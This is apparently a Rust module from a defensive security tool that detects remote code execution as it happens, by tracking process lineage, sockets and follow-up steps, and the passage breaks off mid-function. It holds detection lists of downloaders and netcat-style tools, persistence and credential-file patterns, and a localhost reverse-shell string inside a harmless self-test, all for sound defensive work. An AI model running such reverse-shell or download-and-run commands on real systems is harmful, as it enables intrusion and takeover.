//! Live detection of remote code execution (and what usually follows it).
//!
//! An RCE exploit itself is invisible here: it's an ordinary-looking request or file that only
//! the vulnerable program misreads. What can be seen is what happens next, and fast:
//! - a network service (a program accepting connections from other machines) or a browser or
//!   document app starts a shell, interpreter or downloader;
//! - a command that downloads and runs a script, decodes a hidden one, or opens a reverse shell;
//! - a program that was just downloaded to a temporary folder being run;
//! - then the follow-up: connecting back out, reconnaissance, getting root, staying on at startup.
//!
//! Speed: the process audit is a snapshot taken when the page opens, and short commands
//! (`curl … | sh`) finish between snapshots. Here a background thread reads the list of
//! process ids about ten times a second (on macOS `proc_listallpids`, ~40 µs; `/proc` on
//! Linux) and only looks closer at ids it hasn't seen. A fresh process is re-read for its first
//! 1.5 s, because a shell forks first and becomes `curl` a moment later. Each process is judged
//! by the process audit's rules (`processes::assess`) plus the chain rules below, and related
//! events are grouped into one incident with a timeline. Sockets are read every 2 s while an
//! incident is open (to catch the connection back out) and every 10 s otherwise (to know which
//! programs are network services).
//!
//! `Tracker` is the pure part (rules, lineage, incidents) and is unit-tested; `LiveWatch` runs
//! it against the OS.

use serde::Serialize;
use std::collections::{HashMap, HashSet};
use std::net::IpAddr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::JoinHandle;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use crate::network::{classify_ip, Flag, IpScope, Severity};
use crate::processes::{assess, base_name, is_document_app, is_shell, rank, Ctx, ProcInfo};

/// One process as the tracker knows it.
#[derive(Debug, Clone, Default)]
pub struct ProcLite {
    pub pid: u32,
    pub ppid: Option<u32>,
    pub name: String,
    pub exe: Option<String>,
    pub cmd: String,
    pub uid: Option<u32>,
    /// When the program file was created or last changed (ms), for "just downloaded".
    pub exe_changed_ms: Option<u64>,
    /// Its input or output is an internet socket (read for shells only).
    pub stdio_socket: bool,
}

#[derive(Debug, Serialize, Clone, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub enum StepKind {
    /// The process that set off the incident.
    Trigger,
    /// Another program started in the same chain.
    Exec,
    Download,
    Recon,
    Escalate,
    Persist,
    Connect,
}

#[derive(Debug, Serialize, Clone)]
#[serde(rename_all = "camelCase")]
pub struct Step {
    pub at_ms: u64,
    pub kind: StepKind,
    pub pid: u32,
    pub process: String,
    pub detail: String,
    pub flags: Vec<Flag>,
}

#[derive(Debug, Serialize, Clone)]
#[serde(rename_all = "camelCase")]
pub struct ProcRef {
    pub pid: u32,
    pub name: String,
    pub exe: Option<String>,
    pub cmd: String,
}

#[derive(Debug, Serialize, Clone)]
#[serde(rename_all = "camelCase")]
pub struct Incident {
    pub id: String,
    pub started_at_ms: u64,
    pub last_at_ms: u64,
    pub severity: Severity,
    pub title: String,
    /// What it means, in plain words.
    pub summary: String,
    /// The service or app the chain came from (or the flagged process itself).
    pub origin: ProcRef,
    /// The flagged process, for Investigate / Stop.
    pub suspect: ProcRef,
    pub steps: Vec<Step>,
    /// Found running when the watch started (so its start time is unknown).
    pub preexisting: bool,
}

#[derive(Debug, Serialize, Clone, Default)]
#[serde(rename_all = "camelCase")]
pub struct WatchStats {
    pub started_at_ms: u64,
    pub interval_ms: u64,
    pub ticks: u64,
    pub processes_checked: u64,
    /// Average and worst cost of one check, in microseconds.
    pub avg_tick_us: u64,
    pub max_tick_us: u64,
    pub services: usize,
    pub last_socket_read_ms: Option<u64>,
}

#[derive(Debug, Serialize, Clone, Default)]
#[serde(rename_all = "camelCase")]
pub struct LiveReport {
    pub supported: bool,
    pub running: bool,
    pub stats: WatchStats,
    /// Newest first.
    pub incidents: Vec<Incident>,
    pub error: Option<String>,
}

// ---------- rules (pure) ----------

/// Programs that start shells as their normal job: an interactive session, not an attack.
const LAUNCHERS: &[&str] = &[
    "sshd", "login", "launchd", "systemd", "init", "cron", "crond", "anacron", "atd", "tmux", "tmux: server",
    "screen", "terminal", "iterm2", "warp", "alacritty", "kitty", "wezterm-gui", "ghostty", "hyper",
    "gnome-terminal-server", "konsole", "xterm", "tilix", "xfce4-terminal", "explorer", "conhost",
    "windowsterminal", "openconsole", "code", "code helper", "cursor", "code - insiders", "idea", "pycharm",
    "webstorm", "goland", "clion", "rider", "zed", "sublime_text", "emacs", "vim", "nvim", "make", "sudo",
    "su", "doas", "cupsd", "containerd-shim", "containerd-shim-runc-v2", "runc", "docker", "dockerd",
    "taskeng", "taskhostw", "svchost", "services", "wininit", "winlogon", "services.exe",
];

/// Servers that accept connections from other machines and shouldn't start shells: used when the
/// listening socket itself can't be seen (Linux services running as another user).
const SERVER_NAMES: &[&str] = &[
    "nginx", "httpd", "apache2", "lighttpd", "caddy", "php-fpm", "php-cgi", "w3wp", "tomcat", "catalina",
    "sqlservr", "mysqld", "mariadbd", "postgres", "redis-server", "mongod", "memcached", "elasticsearch",
    "gunicorn", "uwsgi", "uvicorn", "puma", "unicorn", "passenger", "jetty", "vsftpd", "proftpd", "smbd",
];

const DOWNLOADERS: &[&str] = &["curl", "wget", "certutil", "bitsadmin", "invoke-webrequest", "tftp", "ftp", "scp", "nc", "ncat", "netcat", "socat"];

fn is_launcher(name: &str) -> bool {
    let n = base_name(name);
    LAUNCHERS.contains(&n.as_str()) || n.starts_with("code helper") || n.ends_with("terminal")
}

pub fn is_server_name(name: &str) -> bool {
    let n = base_name(name);
    SERVER_NAMES.contains(&n.as_str()) || n.starts_with("php-fpm") || n.starts_with("postgres:")
}

/// A known server by its process name or by how it was started: servers rename themselves in
/// their command line ("nginx: worker process", "postgres: writer"), and a program started
/// through a link carries the link's name there.
pub fn is_server_process(p: &ProcLite) -> bool {
    let first = p.cmd.split_whitespace().next().unwrap_or("").trim_end_matches(':');
    is_server_name(&p.name) || (!first.is_empty() && is_server_name(first))
}

fn is_spawn_of_interest(name: &str) -> bool {
    is_shell(name) || DOWNLOADERS.contains(&base_name(name).as_str())
}

/// What a command does in an attack chain, from its command line.
pub fn step_kind(name: &str, cmd: &str) -> StepKind {
    let c = cmd.to_lowercase();
    let n = base_name(name);
    let has = |s: &str| c.contains(s);
    if ["sudo", "su", "doas", "pkexec"].contains(&n.as_str()) || has("chmod u+s") || has("chmod +s") || has("runas ") {
        return StepKind::Escalate;
    }
    if has("crontab") && !has("crontab -l")
        || has("launchctl load")
        || has("launchctl bootstrap")
        || has("/launchagents/")
        || has("/launchdaemons/")
        || has("systemctl enable")
        || has("/etc/systemd/system/")
        || has("schtasks") && has("/create")
        || has("currentversion\\run")
        || has(">> ~/.bashrc")
        || has(">>~/.bashrc")
        || has(">> ~/.zshrc")
        || has("authorized_keys")
    {
        return StepKind::Persist;
    }
    if ["curl", "wget", "certutil", "bitsadmin", "tftp", "scp"].contains(&n.as_str())
        || has("invoke-webrequest")
        || has("downloadstring")
        || has("downloadfile")
    {
        return StepKind::Download;
    }
    if ["whoami", "id", "uname", "hostname", "ifconfig", "ipconfig", "netstat", "ss", "ps", "groups", "systeminfo", "net", "arp", "dscl", "sw_vers", "env", "printenv"]
        .contains(&n.as_str())
        || has("cat /etc/passwd")
        || has("cat /etc/shadow")
    {
        return StepKind::Recon;
    }
    StepKind::Exec
}

/// Codes from the process audit that belong in an RCE chain (others stay on the Processes page).
const CHAIN_CODES: &[&str] = &[
    "download-and-run",
    "encoded-script",
    "reverse-shell",
    "shell-from-document-app",
    "password-prompt",
    "keychain-access",
    "browser-data",
    "disables-protection",
    "ransomware-prep",
    "miner",
    "masquerading",
    "root-from-user-folder",
    "library-injection",
];

/// Shown when they happen inside a chain, but too common on their own to open an incident:
/// developer tools (gh, git, docker) read their tokens from the keychain all the time.
const STEP_ONLY: &[&str] = &["keychain-access"];

fn flag(code: &'static str, severity: Severity, message: String) -> Flag {
    Flag { code, severity, message }
}

/// Folders where freshly downloaded programs land.
fn in_download_place(exe: &str) -> bool {
    let l = exe.to_lowercase().replace('\\', "/");
    ["/tmp/", "/private/tmp/", "/var/tmp/", "/private/var/tmp/", "/dev/shm/", "/downloads/", "/appdata/local/temp/", "/windows/temp/"]
        .iter()
        .any(|d| l.contains(d))
        || (l.starts_with("/private/var/folders/") && l.contains("/t/"))
}

const FRESH_MS: u64 = 15 * 60_000;

/// How the tracker decides a process is a network service.
pub trait Services {
    /// The process accepts connections from other machines.
    fn is_service(&self, p: &ProcLite) -> bool;
}

/// Rules for one new process: the process audit's (chain-relevant ones) plus lineage and fresh
/// downloads. `ancestors` is parent first.
pub fn judge(p: &ProcLite, ancestors: &[&ProcLite], services: &dyn Services, now_ms: u64, ctx: &Ctx) -> Vec<Flag> {
    let info = ProcInfo { pid: p.pid, ppid: p.ppid, name: p.name.clone(), exe: p.exe.clone(), cmd: p.cmd.clone(), uid: p.uid, ..Default::default() };
    let parent_info = ancestors.first().map(|a| ProcInfo { pid: a.pid, name: a.name.clone(), exe: a.exe.clone(), ..Default::default() });
    let mut out: Vec<Flag> = assess(&info, parent_info.as_ref(), ctx).into_iter().filter(|f| CHAIN_CODES.contains(&f.code)).collect();
    // A shell wired straight to a network connection is a reverse (or bind) shell, whatever its
    // command line says: `bash -c "bash -i >& /dev/tcp/…"` leaves just `bash -i` once it runs.
    if is_shell(&p.name) && p.stdio_socket && !out.iter().any(|f| f.code == "reverse-shell") {
        out.push(flag(
            "reverse-shell",
            Severity::High,
            format!("{}'s input and output are a network connection: someone on another machine can type commands into it (reverse or bind shell)", p.name),
        ));
    }
    let chained = out.iter().any(|f| matches!(f.code, "download-and-run" | "encoded-script" | "reverse-shell"));

    if is_spawn_of_interest(&p.name) {
        // Walk up: an interactive session (terminal, ssh, editor) is normal; a service or a
        // document app further up isn't.
        for a in ancestors.iter().take(6) {
            if is_launcher(&a.name) {
                break;
            }
            if services.is_service(a) {
                out.push(flag(
                    "shell-from-network-service",
                    if chained { Severity::High } else { Severity::Medium },
                    format!("{} was started by {}, which accepts connections from other machines: this is what remote code execution looks like", p.name, a.name),
                ));
                break;
            }
            if is_document_app(&a.name) && !out.iter().any(|f| f.code == "shell-from-document-app") {
                out.push(flag(
                    "shell-from-document-app",
                    Severity::High,
                    format!("{} was started by {} (via {}): a browser or document app opening a command shell is how many attacks begin", p.name, a.name, ancestors[0].name),
                ));
                break;
            }
        }
    }

    if let (Some(exe), Some(changed)) = (&p.exe, p.exe_changed_ms) {
        if in_download_place(exe) && now_ms.saturating_sub(changed) < FRESH_MS {
            let risky_parent = ancestors.iter().take(6).take_while(|a| !is_launcher(&a.name)).any(|a| services.is_service(a) || is_document_app(&a.name));
            out.push(flag(
                "fresh-download-run",
                if risky_parent { Severity::High } else { Severity::Medium },
                format!("Runs a program saved to a temporary or downloads folder {} min ago", now_ms.saturating_sub(changed) / 60_000),
            ));
        }
    }
    out
}

fn worst(flags: &[Flag]) -> Option<Severity> {
    flags.iter().map(|f| f.severity).max_by_key(rank)
}

fn title_for(flags: &[Flag], p: &ProcLite, origin: &ProcLite) -> (String, String) {
    let has = |c: &str| flags.iter().any(|f| f.code == c);
    let origin = &ProcLite { name: display_name(origin), ..origin.clone() };
    if has("reverse-shell") {
        (format!("Reverse shell from {}", p.name), "A command prompt is being handed to another machine: someone may be controlling this computer remotely.".into())
    } else if has("shell-from-network-service") {
        (format!("{} started {}", origin.name, p.name), format!("{} accepts connections from other machines and just started a shell or downloader. If you didn't cause this, it may have been exploited (remote code execution).", origin.name))
    } else if has("shell-from-document-app") {
        (format!("{} opened {}", origin.name, p.name), "A browser or document app started a command shell, which is how malicious documents and pages take over a computer.".into())
    } else if has("download-and-run") {
        ("Downloaded and ran a script".into(), "A command fetched code from the internet and ran it straight away, without saving or checking it.".into())
    } else if has("encoded-script") {
        ("Ran a hidden (encoded) script".into(), "A command decoded a disguised script and ran it, a common way to slip past checks.".into())
    } else if has("fresh-download-run") {
        (format!("Ran {} just after it was downloaded", p.name), "A program saved moments ago to a temporary or downloads folder was started.".into())
    } else {
        (format!("Suspicious: {}", p.name), flags.first().map(|f| f.message.clone()).unwrap_or_default())
    }
}

/// The name to show: a server's own name when it was started through a link or renamed itself.
fn display_name(p: &ProcLite) -> String {
    let first = p.cmd.split_whitespace().next().unwrap_or("").trim_end_matches(':');
    if !is_server_name(&p.name) && !first.is_empty() && is_server_name(first) {
        first.rsplit(['/', '\\']).next().unwrap_or(first).to_string()
    } else {
        p.name.clone()
    }
}

fn proc_ref(p: &ProcLite) -> ProcRef {
    ProcRef { pid: p.pid, name: display_name(p), exe: p.exe.clone(), cmd: p.cmd.clone() }
}

/// An incident stays open for follow-up steps this long after its last activity.
pub const ACTIVE_MS: u64 = 10 * 60_000;
const MAX_INCIDENTS: usize = 100;
const MAX_STEPS: usize = 200;

struct Open {
    incident: Incident,
    /// Processes in the chain: the suspect and everything it starts.
    members: HashSet<u32>,
    /// A service whose further shells join this incident.
    anchor: Option<u32>,
    connections: HashSet<String>,
}

/// The pure part: process table, rules and incidents.
pub struct Tracker {
    pub procs: HashMap<u32, ProcLite>,
    open: Vec<Open>,
    ctx: Ctx,
    me: u32,
    seq: u64,
}

impl Tracker {
    pub fn new(ctx: Ctx, me: u32) -> Self {
        Self { procs: HashMap::new(), open: Vec::new(), ctx, me, seq: 0 }
    }

    fn ancestors(&self, p: &ProcLite) -> Vec<&ProcLite> {
        let mut out = Vec::new();
        let mut next = p.ppid;
        let mut seen = HashSet::new();
        while let Some(pid) = next {
            if !seen.insert(pid) || out.len() >= 12 {
                break;
            }
            let Some(a) = self.procs.get(&pid) else { break };
            out.push(a);
            next = a.ppid;
        }
        out
    }

    fn is_mine(&self, p: &ProcLite) -> bool {
        // The self-test is started by this app but must be judged like anything else.
        if p.cmd.contains(SELF_TEST_MARKER) {
            return false;
        }
        self.me != 0 && (p.pid == self.me || self.ancestors(p).iter().any(|a| a.pid == self.me) || self.sibling_probe(p))
    }

    // Electron runs the samplers in a separate helper. Recognize only the
    // built-in read-only probes from a direct sibling of this exact executable.
    fn sibling_probe(&self, p: &ProcLite) -> bool {
        if !p.name.eq_ignore_ascii_case("powershell.exe") {
            return false;
        }
        let Some(me) = self.procs.get(&self.me) else { return false };
        let Some(parent) = p.ppid.and_then(|pid| self.procs.get(&pid)) else { return false };
        if me.ppid.is_none() || me.ppid != parent.ppid || me.exe.is_none() || me.exe != parent.exe
            || !me.name.eq_ignore_ascii_case("live_bridge.exe")
        {
            return false;
        }
        let Some((_, arg)) = p.cmd.split_once(" -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand ") else {
            return false;
        };
        static PROBES: std::sync::OnceLock<[String; 3]> = std::sync::OnceLock::new();
        PROBES.get_or_init(|| [
            include_str!("../scripts/dns-cache.ps1"),
            include_str!("../scripts/signatures.ps1"),
            crate::admin_access::WINDOWS_SCRIPT,
        ].map(crate::powershell::probe_argument)).iter().any(|probe| probe == arg)
    }

    /// Records a process without judging it (what was running when the watch started).
    pub fn add_existing(&mut self, p: ProcLite) {
        self.procs.insert(p.pid, p);
    }

    pub fn remove(&mut self, pid: u32) {
        self.procs.remove(&pid);
    }

    /// Judges a process found running when the watch started; only clear-cut chains are raised.
    pub fn check_existing(&mut self, services: &dyn Services, now_ms: u64) {
        let pids: Vec<u32> = self.procs.keys().copied().collect();
        for pid in pids {
            let Some(p) = self.procs.get(&pid).cloned() else { continue };
            if self.is_mine(&p) {
                continue;
            }
            let flags: Vec<Flag> = judge(&p, &self.ancestors(&p), services, now_ms, &self.ctx).into_iter().filter(|f| f.severity == Severity::High && !STEP_ONLY.contains(&f.code)).collect();
            if !flags.is_empty() {
                self.open_incident(&p, flags, services, now_ms, true);
            }
        }
    }

    /// A new (or changed: fork, then exec) process. Returns true when it raised or extended an incident.
    pub fn observe(&mut self, p: ProcLite, services: &dyn Services, now_ms: u64) -> bool {
        let pid = p.pid;
        self.procs.insert(pid, p.clone());
        if self.is_mine(&p) {
            return false;
        }
        let ancestors: Vec<u32> = self.ancestors(&p).iter().map(|a| a.pid).collect();
        let flags = judge(&p, &self.ancestors(&p), services, now_ms, &self.ctx);

        // Part of an open chain: a descendant of a member, or another shell from its service.
        let joined = self.open.iter().position(|o| {
            now_ms.saturating_sub(o.incident.last_at_ms) < ACTIVE_MS
                && (o.members.contains(&pid)
                    || p.ppid.is_some_and(|pp| o.members.contains(&pp))
                    || o.anchor.is_some_and(|a| ancestors.first() == Some(&a) && is_spawn_of_interest(&p.name)))
        });
        if let Some(i) = joined {
            let o = &mut self.open[i];
            o.members.insert(pid);
            // A fork that exec'd: update the step it already has rather than adding one.
            if let Some(step) = o.incident.steps.iter_mut().rev().find(|s| s.pid == pid && s.kind != StepKind::Connect) {
                if step.detail == p.cmd {
                    return false;
                }
                step.detail = p.cmd.clone();
                step.process = p.name.clone();
                if step.kind != StepKind::Trigger {
                    step.kind = step_kind(&p.name, &p.cmd);
                }
                step.flags = flags.clone();
            } else if o.incident.steps.len() < MAX_STEPS {
                o.incident.steps.push(Step { at_ms: now_ms, kind: step_kind(&p.name, &p.cmd), pid, process: p.name.clone(), detail: p.cmd.clone(), flags: flags.clone() });
            }
            o.incident.last_at_ms = now_ms;
            Self::rescore(&mut o.incident);
            return true;
        }

        let raise = flags.iter().any(|f| !STEP_ONLY.contains(&f.code) && (f.severity == Severity::High || f.code == "shell-from-network-service"));
        if raise {
            self.open_incident(&p, flags, services, now_ms, false);
            return true;
        }
        false
    }

    fn open_incident(&mut self, p: &ProcLite, flags: Vec<Flag>, services: &dyn Services, now_ms: u64, preexisting: bool) {
        let ancestors = self.ancestors(p);
        let origin = ancestors.iter().take(6).find(|a| services.is_service(a) || is_document_app(&a.name)).copied().unwrap_or(p).clone();
        let anchor = (origin.pid != p.pid && services.is_service(&origin)).then_some(origin.pid);
        let (title, summary) = title_for(&flags, p, &origin);
        self.seq += 1;
        let incident = Incident {
            id: format!("{now_ms}-{}-{}", p.pid, self.seq),
            started_at_ms: now_ms,
            last_at_ms: now_ms,
            severity: worst(&flags).unwrap_or(Severity::Medium),
            title,
            summary,
            origin: proc_ref(&origin),
            suspect: proc_ref(p),
            steps: vec![Step { at_ms: now_ms, kind: StepKind::Trigger, pid: p.pid, process: p.name.clone(), detail: p.cmd.clone(), flags }],
            preexisting,
        };
        self.open.push(Open { incident, members: HashSet::from([p.pid]), anchor, connections: HashSet::new() });
        if self.open.len() > MAX_INCIDENTS {
            self.open.remove(0);
        }
    }

    /// A connection to the internet from some process; added when it belongs to an open chain.
    pub fn observe_connection(&mut self, pid: u32, remote: IpAddr, port: u16, now_ms: u64) -> bool {
        if classify_ip(&remote) != IpScope::Public {
            return false;
        }
        let name = self.procs.get(&pid).map(|p| p.name.clone()).unwrap_or_else(|| format!("pid {pid}"));
        for o in &mut self.open {
            if now_ms.saturating_sub(o.incident.last_at_ms) >= ACTIVE_MS || !o.members.contains(&pid) {
                continue;
            }
            let key = format!("{pid}|{remote}|{port}");
            if !o.connections.insert(key) || o.incident.steps.len() >= MAX_STEPS {
                return false;
            }
            o.incident.steps.push(Step {
                at_ms: now_ms,
                kind: StepKind::Connect,
                pid,
                process: name,
                detail: format!("Connected to {remote} port {port}"),
                flags: vec![],
            });
            o.incident.last_at_ms = now_ms;
            Self::rescore(&mut o.incident);
            return true;
        }
        false
    }

    /// Pids in chains still open, for the connection check.
    pub fn active_members(&self, now_ms: u64) -> HashSet<u32> {
        self.open.iter().filter(|o| now_ms.saturating_sub(o.incident.last_at_ms) < ACTIVE_MS).flat_map(|o| o.members.iter().copied()).collect()
    }

    /// Follow-up steps make a medium incident high: a shell from a service that then connects out,
    /// gets root or sets itself to start again is very unlikely to be innocent.
    fn rescore(i: &mut Incident) {
        let follow_up = i.steps.iter().any(|s| matches!(s.kind, StepKind::Connect | StepKind::Escalate | StepKind::Persist));
        let flagged = i.steps.iter().flat_map(|s| s.flags.iter()).map(|f| f.severity).max_by_key(rank).unwrap_or(Severity::Medium);
        i.severity = if follow_up && i.steps.len() > 1 { Severity::High } else { flagged.max_by_rank(i.severity) };
    }

    pub fn incidents(&self) -> Vec<Incident> {
        let mut out: Vec<Incident> = self.open.iter().map(|o| o.incident.clone()).collect();
        out.sort_by_key(|i| std::cmp::Reverse(i.started_at_ms));
        out
    }
}

trait MaxByRank {
    fn max_by_rank(self, other: Severity) -> Severity;
}
impl MaxByRank for Severity {
    fn max_by_rank(self, other: Severity) -> Severity {
        if rank(&self) >= rank(&other) {
            self
        } else {
            other
        }
    }
}

// ---------- self-test ----------

/// In the self-test's command line, so the watch judges it although this app started it.
pub const SELF_TEST_MARKER: &str = "encshield-self-test";

/// Starts a harmless process whose command line looks like a reverse shell (the shell only
/// waits a few seconds; the rest is a comment), so the page can show detection working.
pub fn self_test() -> Result<u32, String> {
    let mut cmd = if cfg!(windows) {
        let mut c = std::process::Command::new("cmd.exe");
        c.args(["/c", &format!("ping -n 5 127.0.0.1 >nul & rem powershell -enc SQBFAFgA {SELF_TEST_MARKER}")]);
        c
    } else {
        let mut c = std::process::Command::new("/bin/sh");
        c.args(["-c", &format!("sleep 4; true # {SELF_TEST_MARKER}: bash -i >& /dev/tcp/127.0.0.1/9 0>&1")]);
        c
    };
    let child = cmd
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .map_err(|e| format!("Couldn't start the test: {e}"))?;
    let pid = child.id();
    // Reap it in the background so it doesn't linger as a zombie.
    std::thread::spawn(move || {
        let mut child = child;
        let _ = child.wait();
    });
    Ok(pid)
}

// ---------- sockets ----------

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SockRow {
    pub pid: Option<u32>,
    pub local_ip: IpAddr,
    pub local_port: u16,
    pub remote: Option<(IpAddr, u16)>,
    pub listening: bool,
}

/// Rows of `/proc/net/tcp` or `/proc/net/tcp6`: (local, remote, listening, inode).
/// (local ip, local port, remote if connected, listening, inode)
pub type TcpRow = (IpAddr, u16, Option<(IpAddr, u16)>, bool, u64);

pub fn parse_proc_net_tcp(text: &str) -> Vec<TcpRow> {
    fn addr(hex: &str) -> Option<(IpAddr, u16)> {
        let (ip, port) = hex.split_once(':')?;
        let port = u16::from_str_radix(port, 16).ok()?;
        let ip = match ip.len() {
            8 => IpAddr::from(u32::from_str_radix(ip, 16).ok()?.to_le_bytes()),
            32 => {
                let mut b = [0u8; 16];
                for (i, chunk) in (0..32).step_by(8).enumerate() {
                    let word = u32::from_str_radix(&ip[chunk..chunk + 8], 16).ok()?.to_le_bytes();
                    b[i * 4..i * 4 + 4].copy_from_slice(&word);
                }
                IpAddr::from(b)
            }
            _ => return None,
        };
        Some((ip, port))
    }
    text.lines()
        .skip(1)
        .filter_map(|line| {
            let f: Vec<&str> = line.split_whitespace().collect();
            let (local, remote, state, inode) = (addr(f.get(1)?)?, addr(f.get(2)?)?, *f.get(3)?, f.get(9)?.parse().ok()?);
            let listening = state == "0A";
            let remote = (state == "01" && !remote.0.is_unspecified()).then_some(remote);
            Some((local.0, local.1, remote, listening, inode))
        })
        .collect()
}

#[cfg(target_os = "linux")]
fn read_sockets() -> Result<Vec<SockRow>, String> {
    let mut inode_pid: HashMap<u64, u32> = HashMap::new();
    if let Ok(dir) = std::fs::read_dir("/proc") {
        for e in dir.flatten() {
            let Some(pid) = e.file_name().to_str().and_then(|s| s.parse::<u32>().ok()) else { continue };
            if let Ok(fds) = std::fs::read_dir(e.path().join("fd")) {
                for fd in fds.flatten() {
                    if let Ok(target) = std::fs::read_link(fd.path()) {
                        if let Some(inode) = target.to_str().and_then(|t| t.strip_prefix("socket:[")).and_then(|t| t.strip_suffix(']')).and_then(|t| t.parse().ok()) {
                            inode_pid.insert(inode, pid);
                        }
                    }
                }
            }
        }
    }
    let mut rows = Vec::new();
    for file in ["/proc/net/tcp", "/proc/net/tcp6"] {
        let text = std::fs::read_to_string(file).unwrap_or_default();
        for (local_ip, local_port, remote, listening, inode) in parse_proc_net_tcp(&text) {
            rows.push(SockRow { pid: inode_pid.get(&inode).copied(), local_ip, local_port, remote, listening });
        }
    }
    Ok(rows)
}

#[cfg(not(target_os = "linux"))]
fn read_sockets() -> Result<Vec<SockRow>, String> {
    let sockets = if cfg!(target_os = "macos") {
        crate::macos::network::read_sockets()?
    } else {
        crate::powershell::run_hidden("netstat.exe", &["-ano"], &[], Duration::from_secs(10)).map(|o| crate::network::parse_netstat(&o))?
    };
    Ok(sockets
        .into_iter()
        .map(|s| SockRow {
            pid: Some(s.pid),
            local_ip: s.local_ip,
            local_port: s.local_port,
            listening: s.remote.is_none() && s.protocol == "TCP" && s.state.to_uppercase().starts_with("LISTEN"),
            remote: s.remote.filter(|_| s.state.eq_ignore_ascii_case("established")),
        })
        .collect())
}

// ---------- the watcher (OS side) ----------

/// Pids listening for connections from other machines (not just this one).
#[derive(Default)]
struct ServiceSet(HashSet<u32>);

impl Services for ServiceSet {
    fn is_service(&self, p: &ProcLite) -> bool {
        self.0.contains(&p.pid) || is_server_process(p)
    }
}

fn now_ms() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_millis() as u64).unwrap_or(0)
}

/// Every process id, as cheaply as the OS allows.
fn list_pids(sys: &mut sysinfo::System) -> Vec<u32> {
    #[cfg(target_os = "macos")]
    {
        let _ = sys;
        let n = unsafe { libc::proc_listallpids(std::ptr::null_mut(), 0) };
        if n > 0 {
            let mut buf = vec![0i32; n as usize + 128];
            let got = unsafe { libc::proc_listallpids(buf.as_mut_ptr().cast(), (buf.len() * 4) as i32) };
            if got > 0 {
                buf.truncate(got as usize);
                return buf.into_iter().filter(|p| *p > 0).map(|p| p as u32).collect();
            }
        }
        Vec::new()
    }
    #[cfg(target_os = "linux")]
    {
        let _ = sys;
        std::fs::read_dir("/proc").map(|d| d.flatten().filter_map(|e| e.file_name().to_str()?.parse().ok()).collect()).unwrap_or_default()
    }
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    {
        sys.refresh_processes_specifics(sysinfo::ProcessesToUpdate::All, true, sysinfo::ProcessRefreshKind::new());
        sys.processes().keys().map(|p| p.as_u32()).collect()
    }
}

/// Whether standard input or output of `pid` is an internet (TCP/UDP) socket. Local Unix
/// sockets don't count (ssh and editors connect shells through those).
fn stdio_is_inet_socket(pid: u32) -> bool {
    #[cfg(target_os = "macos")]
    {
        // `socket_fdinfo` (sys/proc_info.h): proc_fileinfo (24 bytes), then socket_info whose
        // soi_family sits after vinfo_stat (136), soi_so, soi_pcb, soi_type, soi_protocol: offset
        // 184. Checked against real TCP, TCP6 and Unix sockets.
        const PROC_PIDFDSOCKETINFO: i32 = 3;
        (0..=1).any(|fd| {
            let mut buf = [0u8; 1024];
            let n = unsafe { libc::proc_pidfdinfo(pid as i32, fd, PROC_PIDFDSOCKETINFO, buf.as_mut_ptr().cast(), buf.len() as i32) };
            n >= 188 && matches!(i32::from_ne_bytes([buf[184], buf[185], buf[186], buf[187]]), libc::AF_INET | libc::AF_INET6)
        })
    }
    #[cfg(target_os = "linux")]
    {
        let inodes: Vec<u64> = (0..=1)
            .filter_map(|fd| std::fs::read_link(format!("/proc/{pid}/fd/{fd}")).ok())
            .filter_map(|t| t.to_str()?.strip_prefix("socket:[")?.strip_suffix(']')?.parse().ok())
            .collect();
        !inodes.is_empty()
            && ["/proc/net/tcp", "/proc/net/tcp6", "/proc/net/udp", "/proc/net/udp6"].iter().any(|f| {
                let text = std::fs::read_to_string(f).unwrap_or_default();
                text.lines().skip(1).any(|l| l.split_whitespace().nth(9).and_then(|i| i.parse::<u64>().ok()).is_some_and(|i| inodes.contains(&i)))
            })
    }
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    {
        let _ = pid;
        false
    }
}

/// Internet connections a process has open (remote address and port), read directly so the
/// watch can check the processes of an open incident on every pass. macOS: each socket's
/// `socket_fdinfo` (family at 184, foreign port at 264, foreign address at 296 for IPv6 or 308
/// for IPv4 inside `in_sockinfo`; checked against real connections). Linux: the process's
/// socket inodes looked up in /proc/net/tcp. Windows: none (the slower netstat pass covers it).
fn connections_of(pid: u32) -> Vec<(IpAddr, u16)> {
    #[cfg(target_os = "macos")]
    {
        let n = unsafe { libc::proc_pidinfo(pid as i32, libc::PROC_PIDLISTFDS, 0, std::ptr::null_mut(), 0) };
        if n <= 0 {
            return Vec::new();
        }
        let count = n as usize / std::mem::size_of::<libc::proc_fdinfo>() + 16;
        let mut fds: Vec<libc::proc_fdinfo> = vec![unsafe { std::mem::zeroed() }; count];
        let got = unsafe { libc::proc_pidinfo(pid as i32, libc::PROC_PIDLISTFDS, 0, fds.as_mut_ptr().cast(), (count * std::mem::size_of::<libc::proc_fdinfo>()) as i32) };
        if got <= 0 {
            return Vec::new();
        }
        fds.truncate(got as usize / std::mem::size_of::<libc::proc_fdinfo>());
        let mut out = Vec::new();
        for fd in fds.iter().filter(|f| f.proc_fdtype as i32 == libc::PROX_FDTYPE_SOCKET) {
            let mut buf = [0u8; 1024];
            let len = unsafe { libc::proc_pidfdinfo(pid as i32, fd.proc_fd, 3, buf.as_mut_ptr().cast(), buf.len() as i32) };
            if len < 328 {
                continue;
            }
            let family = i32::from_ne_bytes([buf[184], buf[185], buf[186], buf[187]]);
            let port = u16::from_be_bytes([buf[264], buf[265]]);
            let ip = match family {
                libc::AF_INET => IpAddr::from([buf[308], buf[309], buf[310], buf[311]]),
                libc::AF_INET6 => {
                    let mut a = [0u8; 16];
                    a.copy_from_slice(&buf[296..312]);
                    let v6 = std::net::Ipv6Addr::from(a);
                    v6.to_ipv4_mapped().map(IpAddr::V4).unwrap_or(IpAddr::V6(v6))
                }
                _ => continue,
            };
            if port != 0 && !ip.is_unspecified() {
                out.push((ip, port));
            }
        }
        out
    }
    #[cfg(target_os = "linux")]
    {
        let inodes: HashSet<u64> = std::fs::read_dir(format!("/proc/{pid}/fd"))
